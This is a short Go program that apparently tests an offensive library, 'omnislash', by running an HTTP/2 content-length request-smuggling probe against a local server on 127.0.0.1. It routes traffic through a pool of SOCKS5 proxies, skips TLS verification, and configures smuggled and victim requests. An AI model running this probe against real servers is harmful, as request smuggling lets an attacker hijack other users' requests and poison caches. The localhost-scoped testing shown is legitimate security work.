package main

import (
	"context"
	"crypto/tls"
	"fmt"
	"net"
	"os"
	"strings"
	"time"

	"github.com/skyrimdlyalohov-droid/omnislash"
	"github.com/skyrimdlyalohov-droid/omnislash/probe"
)

type source struct {
	s    *omnislash.Session
	tls  *tls.Config
	addr string
}

func (s source) Dial(ctx context.Context) (net.Conn, error) {
	return s.s.DialTLSContext(ctx, "tcp", s.addr, s.tls)
}

func main() {
	cfg := omnislash.DefaultConfig()
	cfg.AllowDirect = false
	cfg.Scope.Enabled = true
	cfg.Scope.AllowHosts = []string{"127.0.0.1"}
	cfg.Scope.AllowPorts = []int{18443}
	cfg.Scope.AllowPrivate = true
	cfg.Scope.ResolveLocally = true
	cfg.TLSFingerprints = []string{}
	proxies, err := omnislash.ParseProxyList(strings.NewReader("socks5://127.0.0.1:1080\nsocks5://127.0.0.1:1081\n"), "socks5")
	if err != nil {
		panic(err)
	}
	pool, err := omnislash.NewPool(&cfg, proxies, nil)
	if err != nil {
		panic(err)
	}
	dialer := omnislash.NewDialer(pool, nil)
	sess, err := dialer.NewSession(5 * time.Minute)
	if err != nil {
		panic(err)
	}
	defer sess.Close()
	p := &probe.H2CLProbe{
		DeclaredLength: 0, Method: "POST", Path: "/", Authority: "127.0.0.1", Scheme: "https",
		SmuggledMethod: "GET", SmuggledPath: "/omni-h2cl-marker", SmuggledHost: "127.0.0.1",
		VictimMethod: "GET", VictimPath: "/victim", SuccessContains: "OMNI-H2-CL-TP",
		Attempts: 1, Timeout: 5 * time.Second, Idle: 300 * time.Millisecond,
	}
	res, err := p.ExecuteMulti(context.Background(), probe.Target{Addr: "127.0.0.1:18443", Host: "127.0.0.1", Path: "/"}, source{
		s: sess, addr: "127.0.0.1:18443", tls: &tls.Config{InsecureSkipVerify: true, NextProtos: []string{"h2"}, ServerName: "127.0.0.1"},
	})
	fmt.Fprintf(os.Stderr, "err=%v\n", err)
	if res != nil {
		for _, f := range res.Findings {
			fmt.Fprintf(os.Stderr, "finding %s %s %s\n", f.Kind, f.Confidence, f.Detail)
		}
		fmt.Fprintf(os.Stderr, "responses=%d\n", len(res.Responses))
	}
}
